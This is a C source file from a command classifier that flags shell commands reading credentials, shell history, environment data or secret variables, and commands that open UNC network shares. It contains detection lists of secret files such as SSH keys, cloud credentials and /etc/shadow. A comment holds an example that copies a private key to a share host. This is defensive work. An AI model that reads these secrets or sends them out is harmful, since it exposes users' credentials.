/* src/core/cmd_classify.c */
#include "cmd_classify.h"
#include "cmd_classify_internal.h"
#include "cmd_netrules.h"
#include "cmd_secret_rules.h"
#include "xmalloc.h"
#include <string.h>
#include <ctype.h>
#include <stdio.h>
#include <stdlib.h>

#define SENS_PV_NAME 256

#define PRINTF_OPAQUE_NAME "a variable named through an expansion"
#define PRINTF_N_NAME "the variable printf's %n names"

/* ----- Per-segment Linux classification ----- */

/* ----- Sensitive reads -----
 * A command recognised as reading credentials, secrets, the environment or
 * shell history carries CMD_MASK_SENSITIVE and is at least UNKNOWN (the floor
 * is classify_mask_top()'s; spec decision 9, as changed on 2026-12-29). Best effort: a read these rules do not name is not flagged.
 *
 * Two kinds of rule, kept apart on purpose:
 *  - Path and variable rules (sens_scan_text) read the raw text of every
 *    segment under EVERY platform ruleset, so a wrongly detected platform, a
 *    device ruleset that rates the line UNKNOWN early, or a contradicted
 *    session cannot hide them. The text is scanned lexically, quote- and
 *    escape-insensitive, so what sits inside quotes, $(...) and `...`, a
 *    `sh -c` body or an xargs line is seen without relying on the
 *    recursion.
 *  - Command rules (sens_command_rules) need to know the command word, so
 *    they run where classify_linux_segment_raw() has peeled sudo, and only
 *    under LINUX and UNKNOWN (sens_cmd_rules, set per pass). Wrappers
 *    (timeout, nohup, sh -c, ...) reach them through the existing recursion.
 *
 * The first phrase found, in the order the classifier meets the text, is
 * kept in sens_phrase for the whole top-level call; the entry points reset
 * it. It is separate from the class reason so no wrapper prefix touches it. */

#define SENS_CRED "reads credentials"
#define SENS_HIST "reads shell history"
#define SENS_ENV  "reads the environment"
#define SENS_VAR  "reads a secret variable"
#define SENS_STORE "reads stored secrets"
#define SENS_CRON "reads the crontab"
#define SENS_NET_PREFIX CMD_PHRASE_NET_SHARE

/* The loopback predicate of the UNC rule (\\localhost\c$ names this
 * machine): one host of localhost, 127.0.0.0/8, ::1 or [::1], with an
 * optional ":digits" port. */
static int sens_loopback_one(const char *h, size_t n)
{
    if (n == 0) return 0;
    if (h[0] == '[') {
        size_t close = 1;
        while (close < n && h[close] != ']') close++;
        if (close >= n || !tok_eq(h + 1, close - 1, "::1")) return 0;
        size_t r = close + 1;
        if (r == n) return 1;
        if (h[r] != ':' || r + 1 >= n) return 0;
        for (size_t i = r + 1; i < n; i++) if (!isdigit((unsigned char)h[i])) return 0;
        return 1;
    }
    size_t colons = 0, last = 0;
    for (size_t i = 0; i < n; i++) if (h[i] == ':') { colons++; last = i; }
    if (colons > 1) return tok_eq(h, n, "::1");
    size_t hn = n;
    if (colons == 1) {
        if (last + 1 >= n) return 0;
        for (size_t i = last + 1; i < n; i++) if (!isdigit((unsigned char)h[i])) return 0;
        hn = last;
    }
    if (tok_eq_ci(h, hn, "localhost")) return 1;
    if (hn < 9 || hn > 15 || memcmp(h, "127.", 4) != 0) return 0;
    int dots = 0;
    size_t seg = 0;
    int val = 0;
    for (size_t i = 0; i < hn; i++) {
        if (h[i] == '.') {
            if (seg == 0) return 0;
            dots++;
            seg = 0;
            val = 0;
        } else if (isdigit((unsigned char)h[i])) {
            val = val * 10 + (h[i] - '0');
            if (++seg > 3 || val > 255) return 0;
        } else return 0;
    }
    return dots == 3 && seg > 0;
}

/* The whole authority is loopback: no comma list, no second host. */
static int sens_is_loopback(const char *h, size_t n)
{
    if (memchr(h, ',', n)) return 0;
    return sens_loopback_one(h, n);
}

static _Thread_local char sens_phrase[CMD_REASON_MAX];
static _Thread_local int sens_cmd_rules = 0;
static _Thread_local int sens_caret_ruleset = 0;   /* the Unknown ruleset: ^ is cmd's escape */

/* The UNC marker: whether it was noted, and the share hosts that came with
 * it, in the order found. Reading over the network is otherwise a read
 * (maintainer, 2026-12-05); a UNC path is not, because Windows sends the
 * user's NTLM hash to the host it names. */
#define SENS_NET_KEEP 4
#define SENS_NET_HOST_MAX 160
static _Thread_local char sens_net_host[SENS_NET_KEEP][SENS_NET_HOST_MAX];
static _Thread_local int sens_net_stored = 0;
static _Thread_local int sens_net_any = 0;
static _Thread_local int sens_net_unread = 0;   /* a word the UNC rule could not finish reading */

/* The segment's command sends what it is given to another host: a set of the
 * SENS_SEND_* bits (sens_send_rule()). */
static _Thread_local int sens_sends = 0;

static void sens_net_reset(void)
{
    sens_net_stored = 0;
    sens_net_any = 0;
    sens_net_unread = 0;
}

void sens_note(const char *phrase)
{
    if (!sens_phrase[0]) snprintf(sens_phrase, sizeof sens_phrase, "%s", phrase);
}

/* ----- The work budget of one top-level classification -----
 * Brace alternatives, readings, glob components and nested substitutions
 * multiply: a hostile line under the 1,024-byte cap once took seconds. Every
 * scan below spends from one budget per top-level call, in units of about one
 * character comparison (a glob-matcher step, a byte copied or examined, a
 * name rule tried). When it runs out the scan stops and the line is marked
 * (fail closed): the rules could not finish reading it. Everyday commands
 * spend a few thousand units and long ones under 50,000 (the busiest of an
 * 8,500-line corpus, 42,000). A line that uses the budget up takes about
 * 1.5 ms at -O2 for the reviews' brace and glob inputs and about 20 ms for
 * the slowest known (deeply nested substitutions), inside the 50 ms bound, so
 * a batch of hostile commands cannot freeze the window. A
 * long plain line costs about two units a byte, so the limit grows by
 * SENS_WORK_PER_BYTE for each byte of the command: the time stays linear in
 * its length, and a long harmless line (a pasted history entry) is read in
 * full rather than marked. */
#define SENS_COMPLEX CMD_PHRASE_TOO_COMPLEX
#define SENS_WORK_MAX ((size_t)250000)
#define SENS_WORK_PER_BYTE ((size_t)8)
static _Thread_local size_t sens_work = 0;
static _Thread_local size_t sens_work_limit = SENS_WORK_MAX;
static _Thread_local int sens_work_out = 0;
static _Thread_local int sens_core_depth = 0;   /* classify_core() nesting */

/* A fresh budget for a top-level call on a command of `len` bytes. */
static void sens_work_reset(size_t len)
{
    sens_work = 0;
    sens_work_out = 0;
    sens_work_limit = len < ((size_t)-1 - SENS_WORK_MAX) / SENS_WORK_PER_BYTE
                          ? SENS_WORK_MAX + len * SENS_WORK_PER_BYTE
                          : (size_t)-1;
}

/* Spends `units`; 1 (and the line marked) once the budget is gone. */
static int sens_spend(size_t units)
{
    if (sens_work_out) return 1;
    if (units > sens_work_limit - sens_work) {
        sens_work_out = 1;
        sens_note(SENS_COMPLEX);
        return 1;
    }
    sens_work += units;
    return 0;
}

/* Notes that the command opens a network share (a UNC path), with the host
 * when one is known. It sets CMD_MASK_ASKS, so the command never runs
 * unattended. The hosts are kept apart from the first-found phrase and named
 * only when no credential, history or environment phrase exists, so
 * "cat ~/.ssh/id_rsa > //h/s/x" still says what it reads. A host
 * longer than the room keeps its tail, which is its domain. */
static void sens_note_net(const char *host, size_t host_len)
{
    sens_net_any = 1;
    if (!host || host_len == 0) return;
    if (host_len >= SENS_NET_HOST_MAX) {
        host += host_len - (SENS_NET_HOST_MAX - 1);
        host_len = SENS_NET_HOST_MAX - 1;
    }
    for (int i = 0; i < sens_net_stored; i++)
        if (strlen(sens_net_host[i]) == host_len && ci_memcmp(sens_net_host[i], host, host_len) == 0)
            return;
    if (sens_net_stored >= SENS_NET_KEEP) return;
    memcpy(sens_net_host[sens_net_stored], host, host_len);
    sens_net_host[sens_net_stored][host_len] = '\0';
    sens_net_stored++;
}

/* "opens a network share: a, b" in at most CMD_REASON_MAX - 1 bytes; each name
 * that does not fit is cut from its head ("...tail"). 0 when nothing was
 * noted. */
static int sens_net_phrase_build(char *out, size_t cap)
{
    if (!sens_net_any) return 0;
    int shown = sens_net_stored > 3 ? 3 : sens_net_stored;
    if (shown == 0) {
        snprintf(out, cap, "%s", SENS_NET_PREFIX);
        return 1;
    }
    size_t room = cap - 1 - (sizeof SENS_NET_PREFIX ": " - 1);
    size_t each = (room - (size_t)(shown - 1) * 2) / (size_t)shown;
    size_t o = (size_t)snprintf(out, cap, "%s: ", SENS_NET_PREFIX);
    for (int i = 0; i < shown; i++) {
        const char *h = sens_net_host[i];
        size_t hl = strlen(h);
        if (i > 0 && o + 2 < cap) { out[o++] = ','; out[o++] = ' '; }
        if (hl <= each) {
            memcpy(out + o, h, hl);
            o += hl;
        } else {
            memcpy(out + o, "...", 3);
            memcpy(out + o + 3, h + hl - (each - 3), each - 3);
            o += each;
        }
    }
    out[o] = '\0';
    return 1;
}

static int sens_ci_eq(const char *a, size_t al, const char *lit)
{
    return tok_eq_ci(a, al, lit);
}

static int sens_ci_prefix(const char *a, size_t al, const char *lit)
{
    return tok_prefix_ci(a, al, lit);
}

static int sens_ci_suffix(const char *a, size_t al, const char *lit)
{
    size_t ll = strlen(lit);
    return al >= ll && ci_memcmp(a + al - ll, lit, ll) == 0;
}

/* 1 when a variable NAME holds a secret by its spelling: contains SECRET,
 * TOKEN, PASSWORD, PASSWD, PRIVATE, API_KEY or ACCESS_KEY, starts with AWS_,
 * ends in DATABASE_URL (a URL with its password), case-insensitive; or ends
 * in an upper-case _PWD (MYSQL_PWD: a lower-case "orig_pwd" is a directory),
 * except the directory names OLD_PWD, ORIG_PWD, SAVED_PWD, PREV_PWD and
 * LAST_PWD (SAVED_DB_PWD is still a password). */
static int sens_name_is_secret(const char *n, size_t len)
{
    static const char *const needles[] = {
        "SECRET", "TOKEN", "PASSWORD", "PASSWD", "PRIVATE", "API_KEY", "ACCESS_KEY", NULL
    };
    static const char *const dirs[] = { "OLD", "ORIG", "SAVED", "PREV", "LAST", NULL };
    if (len >= 4 && ci_memcmp(n, "AWS_", 4) == 0) return 1;
    if (sens_ci_suffix(n, len, "DATABASE_URL")) return 1;
    if (len > 4 && memcmp(n + len - 4, "_PWD", 4) == 0 && !tok_in_list(n, len - 4, dirs)) return 1;
    for (int i = 0; needles[i]; i++) {
        size_t nl = strlen(needles[i]);
        for (size_t j = 0; j + nl <= len; j++)
            if (ci_memcmp(n + j, needles[i], nl) == 0) return 1;
    }
    return 0;
}

/* Decodes the ANSI-C quoted string $'...' whose '$' is at s[*pi] (s[*pi + 1]
 * is the quote) into out from o, at most up to cap - 1; returns the new
 * length and leaves *pi on the closing quote (or at n - 1). \xHH, \NNN
 * (octal), \n \t \r \a \b \f \v \e and \c (any other character
 * itself, so \\ \' \" ) are read as bash reads them. A NUL is dropped, or with
 * nul_cut ends the string as bash ends it ($'.env\0x' is ".env"); either way
 * sens_ansi_nul is set, so the caller can add the cut reading. Never writes
 * more bytes than it consumes. */
static _Thread_local int sens_ansi_nul = 0;   /* a decoded NUL was seen */

static size_t sens_ansi_c_x(const char *s, size_t n, size_t *pi, char *out, size_t o, size_t cap,
                            int nul_cut)
{
    size_t i = *pi + 2;
    int cut = 0;
    for (; i < n && s[i] != '\''; i++) {
        int v = (unsigned char)s[i];
        if (s[i] == '\\' && i + 1 < n) {
            char e = s[++i];
            switch (e) {
            case 'n': v = '\n'; break;
            case 't': v = '\t'; break;
            case 'r': v = '\r'; break;
            case 'a': v = '\a'; break;
            case 'b': v = '\b'; break;
            case 'f': v = '\f'; break;
            case 'v': v = '\v'; break;
            case 'e': case 'E': v = 0x1b; break;
            case 'x': {
                int k = 0;
                v = 0;
                while (k < 2 && i + 1 < n && isxdigit((unsigned char)s[i + 1])) {
                    char h = s[++i];
                    v = v * 16 + (h <= '9' ? h - '0' : (h | 0x20) - 'a' + 10);
                    k++;
                }
                if (!k) v = 'x';
                break;
            }
            default:
                if (e >= '0' && e <= '7') {
                    int k = 1;
                    v = e - '0';
                    while (k < 3 && i + 1 < n && s[i + 1] >= '0' && s[i + 1] <= '7') {
                        v = v * 8 + (s[++i] - '0');
                        k++;
                    }
                    v &= 0xFF;
                } else {
                    v = (unsigned char)e;
                }
            }
        }
        if (v == 0) {
            sens_ansi_nul = 1;
            cut = nul_cut;
        }
        if (v != 0 && !cut && o + 1 < cap) out[o++] = (char)v;
    }
    *pi = i < n ? i : n - 1;
    return o;
}

static size_t sens_ansi_c(const char *s, size_t n, size_t *pi, char *out, size_t o, size_t cap)
{
    return sens_ansi_c_x(s, n, pi, out, o, cap, 0);
}

/* Where ANSI-C quoting can open: a "$'" outside single and double quotes,
 * its '$' not escaped. The '$' that ends a single-quoted string ('^$') or
 * sits inside double quotes ("x$'") opens nothing. Feed every byte, in
 * order, to sens_quote_step(); it answers 1 when the byte at i is the '$'
 * of a real "$'" start, and 2 when it is the '$' of a real "$\"" (locale
 * quoting, a double-quoted string once translated). */
typedef struct { int sq, dq, esc, dq_ansi; } SensQuote;

static int sens_quote_step(SensQuote *q, const char *s, size_t n, size_t i)
{
    char c = s[i];
    int esc = q->esc;
    q->esc = 0;
    if (q->sq) {
        if (c == '\'') q->sq = 0;
        return 0;
    }
    if (esc) return 0;
    if (c == '\\') { q->esc = 1; return 0; }
    if (c == '"') { q->dq = !q->dq; return 0; }
    /* dq_ansi: bash 5.3 decodes $'...' in the word of a double-quoted
     * "${x:-$'...'}"; that reading opens it inside double quotes too */
    if (q->dq) return q->dq_ansi && c == '$' && i + 1 < n && s[i + 1] == '\'';
    if (c == '\'') { q->sq = 1; return 0; }
    if (c == '$' && i + 1 < n && s[i + 1] == '"') return 2;
    return c == '$' && i + 1 < n && s[i + 1] == '\'';
}

/* A word with the quotes and escapes of every reading taken off ($'...'
 * decoded where it really opens, sens_quote_step()), copied to out
 * (NUL-terminated, truncated to cap). */
static int sens_plain(const char *tok, size_t len, char *out, size_t cap)
{
    size_t o = 0;
    int cut = 0;
    SensQuote q = { 0, 0, 0, 0 };
    for (size_t i = 0; i < len; i++) {
        char c = tok[i];
        if (sens_quote_step(&q, tok, len, i) == 1) {
            o = sens_ansi_c(tok, len, &i, out, o, cap);
            if (o + 1 >= cap) { cut = 1; break; }
            continue;
        }
        if (c == '\'' || c == '"' || c == '\\') continue;
        if (o + 1 >= cap) { cut = 1; break; }
        out[o++] = c;
    }
    out[o] = '\0';
    return cut;
}

/* 1 when a variable NAME holds the path of a secret file: HISTFILE,
 * KUBECONFIG, PGPASSFILE (case-insensitive). Its value is not a secret;
 * the file it names is, so it counts only where a command may read it. */
static int sens_name_is_secret_path(const char *n, size_t len)
{
    static const char *const names[] = { "HISTFILE", "KUBECONFIG", "PGPASSFILE", NULL };
    for (int i = 0; names[i]; i++)
        if (sens_ci_eq(n, len, names[i])) return 1;
    return 0;
}

/* Set while sens_scan_text() reads a segment whose command only names a
 * path ("echo", "ls -l", "test -f"): a variable holding a secret file's path
 * is then not a read of the secret. */
static _Thread_local int sens_path_names_only = 0;

static int sens_var_is_secret(const char *n, size_t len)
{
    return sens_name_is_secret(n, len) || (!sens_path_names_only && sens_name_is_secret_path(n, len));
}

/* The $VAR, ${VAR...}, %VAR%, $env:VAR and ${env:VAR} forms in one word
 * (spaces and shell operators already split it). */
static int sens_var_in_word(const char *t, size_t n)
{
    for (size_t i = 0; i < n; i++) {
        if (t[i] == '$' && i + 1 < n) {
            size_t j = i + 1;
            if (t[j] == '{') {
                size_t k = j + 1;
                size_t close = k;
                while (close < n && t[close] != '}') close++;
                size_t after = j;   /* where the scan resumes */
                if (k < close && t[k] == '!') {
                    char last = t[close - 1];
                    if (close - 1 > k && (last == '*' || last == '@')) return 1;
                    after = close;
                } else {
                    if (k < close && t[k] == '#') k++;
                    if (close - k >= 4 && ci_memcmp(t + k, "env:", 4) == 0) k += 4;
                    size_t nl = var_name_len(t + k, t + close);
                    if (nl > 0 && sens_var_is_secret(t + k, nl)) return 1;
                    /* The operator and operand ("${X:-$TOKEN}") are scanned
                     * for references too, one pass over the same word. */
                    if (nl > 0) after = k + nl - 1;
                }
                i = after;
                continue;
            }
            if (n - j >= 4 && ci_memcmp(t + j, "env:", 4) == 0) j += 4;
            size_t nl = var_name_len(t + j, t + n);
            if (nl > 0) {
                if (sens_var_is_secret(t + j, nl)) return 1;
                i = j + nl - 1;
            }
        } else if (t[i] == '%') {
            size_t nl = var_name_len(t + i + 1, t + n);
            if (nl > 0 && i + 1 + nl < n && t[i + 1 + nl] == '%') {
                if (sens_var_is_secret(t + i + 1, nl)) return 1;
                i += nl + 1;
            }
        }
    }
    return 0;
}

/* The next non-empty '/'-separated component of [*p, end). */
static int sens_comp_next(const char **p, const char *end, const char **s, size_t *l)
{
    while (*p < end && **p == '/') (*p)++;
    if (*p >= end) return 0;
    *s = *p;
    while (*p < end && **p != '/') (*p)++;
    *l = (size_t)(*p - *s);
    return 1;
}

/* A glob-bearing path token ('*', '?', '[' or '{' and a '/') is sensitive
 * when it lies under a home directory's dot-entries (~/. $HOME/. /root/.
 * /home/<x>/.) or names .ssh, .aws, .kube, .gnupg or .config/gcloud: so
 * the glob in a dot-entry of the home directory is sensitive, while a
 * release-file glob under /etc and a bare listing of /home are not. */
static int sens_glob_path_sensitive(const char *t, size_t n)
{
    static const char *const homes[] = {
        "~/.", "$HOME/.", "${HOME}/.", "%USERPROFILE%/.", "/root/.", NULL
    };
    static const char *const names[] = {
        ".ssh", ".aws", ".kube", ".gnupg", ".config/gcloud", NULL
    };
    int glob = 0, slash = 0;
    for (size_t i = 0; i < n; i++) {
        if (strchr("*?[{", t[i])) glob = 1;
        if (t[i] == '/') slash = 1;
    }
    if (!glob || !slash) return 0;
    for (int i = 0; homes[i]; i++)
        if (sens_ci_prefix(t, n, homes[i])) return 1;
    if (sens_ci_prefix(t, n, "/home/")) {
        size_t j = 6;
        while (j < n && t[j] != '/') j++;
        if (j > 6 && j + 1 < n && t[j] == '/' && t[j + 1] == '.') return 1;
    }
    for (int i = 0; names[i]; i++) {
        size_t nl = strlen(names[i]);
        for (size_t j = 0; j + nl <= n; j++)
            if (ci_memcmp(t + j, names[i], nl) == 0) return 1;
    }
    return 0;
}

/* "wg0.conf", "wg-quick.conf"-style names: wg, digits or a dash tail, .conf. */
static int sens_name_is_wg(const char *n, size_t len)
{
    size_t i = 2;
    while (i + 5 < len && (isalnum((unsigned char)n[i]) || n[i] == '-' || n[i] == '_')) i++;
    return i + 5 == len;
}

/* The phrase for one component cs[0..cl) of a path, given the component
 * before it, whether it is the last one and whether a "proc" came before. */
static const char *sens_comp_phrase(const char *cs, size_t cl, const char *prev, size_t prev_len,
                                    int last, int saw_proc)
{
    (void)sens_spend(64);   /* about sixty name rules */
    if (sens_ci_eq(cs, cl, ".ssh") ||
        sens_ci_prefix(cs, cl, "id_rsa") || sens_ci_prefix(cs, cl, "id_ed25519") ||
        sens_ci_prefix(cs, cl, "id_ecdsa") || sens_ci_prefix(cs, cl, "id_dsa") ||
        sens_ci_suffix(cs, cl, ".pem") || sens_ci_suffix(cs, cl, ".key") ||
        sens_ci_eq(cs, cl, ".netrc") || sens_ci_eq(cs, cl, "_netrc") ||
        sens_ci_eq(cs, cl, ".pgpass") || sens_ci_eq(cs, cl, ".my.cnf") ||
        sens_ci_eq(cs, cl, ".mylogin.cnf") || sens_ci_eq(cs, cl, "wp-config.php") ||
        sens_ci_eq(cs, cl, ".npmrc") || sens_ci_eq(cs, cl, ".pypirc") ||
        sens_ci_eq(cs, cl, ".terraformrc") || sens_ci_eq(cs, cl, ".vault-token") ||
        sens_ci_eq(cs, cl, "credentials.json") || sens_ci_eq(cs, cl, "secrets.yml") ||
        sens_ci_eq(cs, cl, "secrets.yaml") ||
        sens_ci_suffix(cs, cl, ".p12") || sens_ci_suffix(cs, cl, ".pfx") ||
        sens_ci_suffix(cs, cl, ".kdbx") ||
        (sens_ci_prefix(cs, cl, "ssh_host_") &&
         (sens_ci_suffix(cs, cl, "_key") || memchr(cs, '*', cl) || memchr(cs, '?', cl) ||
          memchr(cs, '[', cl))) ||
        (prev && sens_ci_eq(prev, prev_len, "ssh") &&
         (memchr(cs, '*', cl) || memchr(cs, '?', cl) || memchr(cs, '[', cl))) ||
        sens_ci_eq(cs, cl, ".htpasswd") || sens_ci_prefix(cs, cl, "terraform.tfstate") ||
        sens_ci_suffix(cs, cl, ".keytab") || sens_ci_suffix(cs, cl, ".tfstate") ||
        sens_ci_eq(cs, cl, "application_default_credentials.json") ||
        sens_ci_eq(cs, cl, ".s3cfg") || sens_ci_eq(cs, cl, ".boto") ||
        sens_ci_suffix(cs, cl, ".ppk") || sens_ci_suffix(cs, cl, ".ovpn") ||
        sens_ci_suffix(cs, cl, ".tfvars") || sens_ci_suffix(cs, cl, ".tfvars.json") ||
        sens_ci_eq(cs, cl, "credentials.tfrc.json") ||
        (sens_ci_prefix(cs, cl, "wg") && sens_ci_suffix(cs, cl, ".conf") &&
         sens_name_is_wg(cs, cl)) ||
        (sens_ci_prefix(cs, cl, "client_secret") && sens_ci_suffix(cs, cl, ".json")) ||
        (prev && sens_ci_eq(prev, prev_len, ".docker") && sens_ci_eq(cs, cl, "config.json")) ||
        (prev && sens_ci_eq(prev, prev_len, "gh") && sens_ci_eq(cs, cl, "hosts.yml")) ||
        sens_ci_eq(cs, cl, ".git-credentials") || cmd_secret_file(prev, prev_len, cs, cl, last) ||
        (last && (sens_ci_eq(cs, cl, ".env") || sens_ci_prefix(cs, cl, ".env."))) ||
        (prev && sens_ci_eq(prev, prev_len, ".aws") && sens_ci_eq(cs, cl, "credentials")) ||
        (prev && sens_ci_eq(prev, prev_len, ".kube") && sens_ci_eq(cs, cl, "config")) ||
        (prev && sens_ci_eq(prev, prev_len, "etc") &&
         (sens_ci_eq(cs, cl, "shadow") || sens_ci_eq(cs, cl, "gshadow") ||
          sens_ci_eq(cs, cl, "shadow-") || sens_ci_eq(cs, cl, "gshadow-") ||
          sens_ci_eq(cs, cl, "sudoers") || sens_ci_eq(cs, cl, "sudoers.d"))))
        return SENS_CRED;
    if (sens_ci_eq(cs, cl, ".history") || sens_ci_suffix(cs, cl, "_history") ||
        sens_ci_eq(cs, cl, "ConsoleHost_history.txt") || sens_ci_suffix(cs, cl, ".HistorySavePath"))
        return SENS_HIST;
    if (saw_proc && sens_ci_eq(cs, cl, "environ")) return SENS_ENV;
    return NULL;
}

/* Names a glob component is tried against: a pattern that can match one of
 * them ("shad*", ".en?", "enviro?") names it. */
static const char *const sens_glob_names[] = {
    ".ssh", "id_rsa", "id_ed25519", "id_ecdsa", "id_dsa", ".netrc", "_netrc", ".pgpass",
    ".my.cnf", ".mylogin.cnf", "wp-config.php", ".npmrc", ".pypirc", ".terraformrc",
    ".vault-token", "credentials.json", "secrets.yml", "secrets.yaml", ".htpasswd", ".s3cfg",
    ".boto", ".git-credentials", ".env", "shadow", "gshadow", "shadow-", "gshadow-", "sudoers",
    "sudoers.d", "credentials", "config", "hosts.yml", "config.json", ".history",
    ".bash_history", ".zsh_history", "environ", "application_default_credentials.json",
    "terraform.tfstate", NULL
};

/* Extensions that make any file a secret: a glob that can end in one of them
 * with the extension's first two characters fixed ("server.k*", "*.p?m")
 * names it. */
static const char *const sens_glob_exts[] = {
    ".pem", ".key", ".p12", ".pfx", ".kdbx", ".ppk", ".ovpn", ".tfvars", ".keytab",
    ".tfstate", NULL
};

/* One position of a glob: '*' (any run), '?' or a "[...]" class (any one
 * character; a class is read as a wildcard, never missing a match), or a
 * literal character. */
#define SENS_GT_STAR 0
#define SENS_GT_ANY 1
#define SENS_GT_LIT 2
#define SENS_GLOB_TOKS 128

typedef struct {
    unsigned char kind;
    char c;
} SensGlobTok;

/* Splits p[0..pl) into positions, a run of '*' collapsed into one. Returns
 * the count, or -1 when there are more than SENS_GLOB_TOKS. */
static int sens_glob_tokens(const char *p, size_t pl, SensGlobTok *t)
{
    int n = 0;
    static const char delims[] = ":=.";
    unsigned char no_close[3] = { 0, 0, 0 };
    for (size_t i = 0; i < pl;) {
        SensGlobTok k;
        if (p[i] == '*') {
            while (i < pl && p[i] == '*') i++;
            k.kind = SENS_GT_STAR;
            k.c = '*';
        } else if (p[i] == '?') {
            i++;
            k.kind = SENS_GT_ANY;
            k.c = '?';
        } else if (p[i] == '[') {
            size_t e = i + 1;
            if (e < pl && (p[e] == '!' || p[e] == '^')) e++;
            if (e < pl && p[e] == ']') e++;
            while (e < pl && p[e] != ']') {
                /* "[:alpha:]", "[=w=]", "[.x.]" inside the class: their ']'
                 * does not close it ("shado[[:alpha:]]" is one position).
                 * A delimiter with no close left is not searched again, so
                 * the scan stays linear. */
                const char *dl = p[e] == '[' && e + 1 < pl && p[e + 1] ? strchr(delims, p[e + 1]) : NULL;
                if (dl && !no_close[dl - delims]) {
                    size_t q = e + 2;
                    while (q + 1 < pl && !(p[q] == *dl && p[q + 1] == ']')) q++;
                    if (q + 1 < pl) { e = q + 2; continue; }
                    no_close[dl - delims] = 1;
                }
                e++;
            }
            if (e < pl) {
                i = e + 1;
                k.kind = SENS_GT_ANY;
                k.c = '?';
            } else {
                i++;
                k.kind = SENS_GT_LIT;
                k.c = '[';
            }
        } else {
            k.kind = SENS_GT_LIT;
            k.c = p[i++];
        }
        if (n >= SENS_GLOB_TOKS) return -1;
        t[n++] = k;
    }
    return n;
}

static int sens_glob_tok_eq(const SensGlobTok *k, char c)
{
    return k->kind == SENS_GT_ANY || tolower((unsigned char)k->c) == tolower((unsigned char)c);
}

/* Case-insensitive match of glob positions t[0..n) against s[0..sl). The
 * iterative form with one backtrack point (the last '*'): O(n * sl), never
 * exponential, whatever the pattern. */
static int sens_glob_match_toks(const SensGlobTok *t, int n, const char *s, size_t sl)
{
    int ti = 0, star_t = -1;
    size_t si = 0, star_s = 0;
    size_t steps = 1;
    while (si < sl) {
        steps++;
        if (ti < n && t[ti].kind == SENS_GT_STAR) {
            star_t = ++ti;
            star_s = si;
            continue;
        }
        if (ti < n && sens_glob_tok_eq(&t[ti], s[si])) {
            ti++;
            si++;
            continue;
        }
        if (star_t < 0) { (void)sens_spend(steps); return 0; }
        ti = star_t;
        si = ++star_s;
    }
    while (ti < n && t[ti].kind == SENS_GT_STAR) ti++;
    (void)sens_spend(steps + (size_t)n);
    return ti == n;
}

/* 1 on a match, 0 on none, -1 when the glob has more positions than the
 * matcher keeps (the caller fails closed). */
static int sens_glob_match(const char *p, size_t pl, const char *s, size_t sl)
{
    SensGlobTok t[SENS_GLOB_TOKS];
    int n = sens_glob_tokens(p, pl, t);
    if (n < 0) return -1;
    return sens_glob_match_toks(t, n, s, sl);
}

/* 1 when the glob t[0..n) matches some name ending in ext, with the ext's
 * first two characters taken by fixed positions of the glob (a '*' may cover
 * the rest of the ext, and anything before it). reach[j] is whether the
 * positions so far can have matched ext[0..j); j == 0 is "still before the
 * ext". */
static int sens_glob_ends_in(const SensGlobTok *t, int n, const char *ext)
{
    size_t el = strlen(ext);
    unsigned char reach[16], next[16];
    if (el < 2 || el >= sizeof reach) return 0;
    if (sens_spend((size_t)n * (el + 1) + 1)) return 0;
    memset(reach, 0, sizeof reach);
    reach[0] = 1;
    for (int i = 0; i < n; i++) {
        memset(next, 0, sizeof next);
        for (size_t j = 0; j <= el; j++) {
            if (!reach[j]) continue;
            if (t[i].kind == SENS_GT_STAR) {
                next[j] = 1;
                if (j >= 2)
                    for (size_t k = j; k <= el; k++) next[k] = 1;
            } else {
                if (j == 0) next[0] = 1;
                if (j < el && sens_glob_tok_eq(&t[i], ext[j])) next[j + 1] = 1;
            }
        }
        memcpy(reach, next, sizeof reach);
    }
    return reach[el];
}

/* Parent directories whose children are sensitive by name ("etc/shadow",
 * ".aws/credentials"): a glob parent that can be one of them is tried as it.
 * A glob that does not open with '.', '?' or '[' cannot match a dot-name. */
static const char *const sens_glob_parents[] = { "etc", ".aws", ".kube", ".docker", "gh", "ssh", NULL };

/* The phrase a glob component cs[0..cl) names, NULL when none. A sensitive
 * name must match it with enough fixed positions (a literal, '?' or a class;
 * '*' fixes nothing): one when the name is sensitive only because of its
 * parent and the parent is that one (etc/s*, proc/1/en*), two for a dot-file
 * glob (".e*"), three elsewhere ("*_rsa"). "*.json" is judged by its
 * extension alone, so "*.json" and "*.yml" name nothing. */
static const char *sens_glob_comp_phrase(const char *cs, size_t cl, const char *prev,
                                         size_t prev_len, int last, int saw_proc, int under_proc)
{
    SensGlobTok t[SENS_GLOB_TOKS];
    int n = sens_glob_tokens(cs, cl, t);
    if (n < 0) return SENS_COMPLEX;   /* too many positions to judge: fail closed */
    if (sens_spend(cl + 1)) return SENS_COMPLEX;
    size_t fixed = 0;
    int first_fixed = -1;
    for (int i = 0; i < n; i++)
        if (t[i].kind != SENS_GT_STAR) {
            fixed++;
            if (first_fixed < 0) first_fixed = i;
        }
    int ext_form = n > 0 && t[0].kind == SENS_GT_STAR && first_fixed == 1 &&
                   t[1].kind == SENS_GT_LIT && t[1].c == '.';
    int parent = under_proc;
    for (int i = 0; sens_glob_parents[i] && prev; i++)
        if (sens_ci_eq(prev, prev_len, sens_glob_parents[i]) && strcmp(sens_glob_parents[i], "gh"))
            parent = 1;
    if (prev && (sens_ci_eq(prev, prev_len, ".ssh") || sens_ci_eq(prev, prev_len, ".gnupg")))
        parent = 1;
    size_t elsewhere = (cl > 0 && cs[0] == '.') ? 2 : 3;
    /* Too few fixed positions to name anything: one is the least a name
     * needs (under a sensitive parent), two otherwise, and an extension
     * needs two. "*" and a run of them name nothing, at no cost. */
    if (fixed < (parent ? 1u : 2u)) return NULL;
    if (!ext_form) {
        for (int g = 0; sens_glob_names[g]; g++) {
            const char *nm = sens_glob_names[g];
            size_t nl = strlen(nm);
            if (!sens_glob_match_toks(t, n, nm, nl)) continue;
            if (sens_work_out) return SENS_COMPLEX;
            const char *ph = sens_comp_phrase(nm, nl, prev, prev_len, last, saw_proc);
            if (!ph) continue;
            int by_parent = sens_comp_phrase(nm, nl, NULL, 0, last, 0) == NULL;
            if (fixed >= ((by_parent && parent) ? 1 : elsewhere)) return ph;
        }
    }
    for (int e = 0; sens_glob_exts[e]; e++)
        if (sens_glob_ends_in(t, n, sens_glob_exts[e])) return SENS_CRED;
    return sens_work_out ? SENS_COMPLEX : NULL;
}

static int sens_has_glob(const char *s, size_t n)
{
    for (size_t i = 0; i < n; i++)
        if (s[i] == '*' || s[i] == '?' || s[i] == '[') return 1;
    return 0;
}

#define SENS_PATH_DEPTH 64

